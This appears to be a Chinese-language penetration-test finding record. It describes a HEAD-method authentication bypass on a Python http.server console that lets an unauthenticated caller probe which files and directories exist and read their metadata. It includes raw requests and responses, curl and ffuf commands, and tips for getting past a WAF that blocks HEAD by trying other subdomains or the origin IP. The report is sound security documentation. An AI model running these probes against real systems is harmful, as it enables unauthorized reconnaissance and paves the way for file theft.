# HEAD 方法绕过应用鉴权 → 未鉴权静态处理器 → 文件/目录存在性盲读

## 0. 指纹 / 前置条件

- 目标为自研控制台（本例：后端 Python `http.server` + 自研 GET 路由，Cloudflare 前置）。
- 关键特征：**GET 与 HEAD 走不同的处理器**。
  - `GET` → 应用路由，未知/静态路径一律 `303 See Other, Location: /login`（鉴权生效）。
  - `HEAD` → `http.server` 的 `SimpleHTTPRequestHandler.do_HEAD` 兜底，**完全不做鉴权**，直接以进程工作目录为根做文件系统查找。
- 无需任何 Cookie / Token / 会话；唯一外部前提是前置 CDN/WAF 放行 `HEAD`。

## 1. 判据三连（必须同时成立才算数）

### (1) GET 侧基线：应用鉴权确实在生效
```
GET /server.py HTTP/1.1
Host: <HOST>
User-Agent: Mozilla/5.0
```
```
HTTP/1.1 303 See Other
Location: /login
Content-Length: 0
```

### (2) 同一路径换 HEAD：落到未鉴权静态处理器
```
HEAD /server.py HTTP/1.1
Host: <HOST>
User-Agent: Mozilla/5.0
```
```
HTTP/1.1 200 OK
Content-Type: text/x-python
Content-Length: 23290
Last-Modified: Sun, 08 Nov 2026 07:25:52 GMT
```
→ 泄露后端源码文件名、精确字节数、修改时间；`200 vs 404` 即文件存在性 oracle。

### (3) 以进程工作目录为根，可探任意文件/目录
```
HEAD /data HTTP/1.1
Host: <HOST>
```
```
HTTP/1.1 301 Moved Permanently
Location: /data/
```
```
HEAD /data/ HTTP/1.1
Host: <HOST>
```
```
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
```
→ HEAD 无 body，但 `200 + text/html` 说明服务器已生成目录列表（GET 该路径需凭据时为 401 鉴权门）。

### (4) 根目录同名文件同样命中，构成完整源码目录指纹
```
HEAD /index.html  → 200 text/html  Last-Modified 2026-11-08 14:10:06
HEAD /login.html  → 200 text/html  Last-Modified 2026-11-05 06:29:51
GET  /index.html  → 303 Location: /login   （对照：GET 被应用接管）
```

## 2. curl 复现（最小集）

```bash
H=https://<HOST>
UA='Mozilla/5.0'

# 基线：GET 被应用路由拦
curl -sk --noproxy '*' -A "$UA" -D - -o /dev/null "$H/server.py"        # 期望 303 -> /login

# 主判据：HEAD 落到静态处理器
curl -sk --noproxy '*' -A "$UA" -I "$H/server.py"                      # 期望 200 text/x-python + Content-Length + Last-Modified

# 目录存在性
curl -sk --noproxy '*' -A "$UA" -I "$H/data"                           # 301 -> /data/
curl -sk --noproxy '*' -A "$UA" -I "$H/data/"                          # 200 text/html
```

## 3. 批量盲读字典

对常见源码 / 配置 / 数据名做 HEAD 批量探测，按状态码分档：

| 回显 | 含义 |
|---|---|
| `200` + `Content-Type/Length/Last-Modified` | 文件存在，且命中未鉴权静态处理器 |
| `301` + `Location: <path>/` | 是真实目录 |
| `404` | 不存在 |
| `303 Location: /login` | 该路径属于应用命名空间，被路由接管（未命中静态 handler） |

ffuf 必须显式用 HEAD（否则默认 GET 全部 303，掩盖真相）：
```bash
ffuf -s -X HEAD -w names.txt -u "$H/FUZZ" \
     -H "User-Agent: $UA" -mc 200,301,302,401,403
```

## 4. 结果与本链意义

- 确认后端源码 `server.py`（23290B，2026-11-08 07:25:52 GMT）、页面 `index.html` / `login.html` 存在。
- 确认 `/data` 为受保护数据目录（`GET /data/*` 为 401 鉴权门）。
- 由此把后续「拿一个文件读原语」（目录穿越 / Range / 备份文件 / 静态映射）的打击目标从盲猜变成**已知精确文件名 + 字节数 + mtime**，命中后可直接用这些元数据校验读回内容的完整性。
- 对 `/data/` 下的常见数据库/配置/账号文件名做 HEAD 探测均为 404，未发现可直接读取的数据文件——即本漏洞单独只提供存在性/元数据，不等于文件读取。

## 5. 失败时的常见原因

1. **前置 CDN/WAF 拦 HEAD**：返回 403 / 405 / 空响应 —— 换个子域或换源站 IP 试；确认是否只是 WAF 规则拦 `HEAD`。
2. **应用显式实现了 `do_HEAD` 并复用同一鉴权**：所有 HEAD 也 303 → 该裂隙不存在。
3. **静态根不是进程工作目录**：此时探到的路径与源码树不对应，`/server.py` 会 404，需要从首页引用的静态资源路径反推文档根。
4. **只能拿到 header 元数据**：HEAD 无 body，本身读不到内容；必须再找一个 GET 读原语，不要把「200 存在」误报成「文件可读/可下载」。
5. **把 GET 的 303 当成 404**：303 是应用路由的正常兜底，不代表路径不存在，必须补做 HEAD 对照。
6. **代理污染结论**：本机有 TUN/fake-IP/全局代理时，curl 不加 `--noproxy '*'` 会拿到代理拦截页，误判成存在或不存在。
7. **HEAD 回 501**：静态处理器未实现 `do_HEAD`，或中间层不支持该方法（如部分 CDN/网关）；此时换方法或换入口。

## 6. 复核与增量（finding_id 1644，2026-11-09 13:40 UTC；同 code 合并）

同一目标再次独立验证，结论一致，并补齐以下判据（零凭据、全程只读）：

- **源码文件已更新（版本指纹可复用）**：
  `HEAD /server.py` → `200 / text/x-python / Content-Length: 25109 / Last-Modified: Mon, 09 Nov 2026 13:40:26 GMT`，连续 3/3 逐项一致。
  上一轮为 `23290B / 2026-11-08 07:25:52 GMT` —— 两次差异说明该文件被重新部署过，正好证明 `Content-Length + Last-Modified` 可作为「同一路径不同时刻」的版本指纹，也说明每次复现都必须重新取当前值，不要照抄旧字节数。
- **阴性对照（必做）**：`HEAD /<随机串>.py` → `404 / text/html`，排除 200 是 catch-all 误报。
- **app 路由对照**：`HEAD /api/`、`HEAD /v1/staff/`、`HEAD /health` → 全部 `404`，说明 HEAD 根本不进应用路由，落的是以 Web 根为 document root 的静态处理器。
- **方法指纹**：`OPTIONS /api/` → `501 / 360B "Unsupported method ('OPTIONS')"`，`PUT /server.py` → `501 / 356B`，错误页为标准 Python `BaseHTTPRequestHandler` 模板，用于确认后端实现。
- **处理器差分复核**：`HEAD /data/` → `200 / text/html`，同路径 `GET /data/` → `401 / 49B {"ok": false, "error": "authentication required"}`。
- **边界（不要越级宣称）**：`GET /server.py` 仍是 `303 → /login`，正文依旧取不到；本条目只提供元数据盲读，本次未取得源码内容，故定级 low。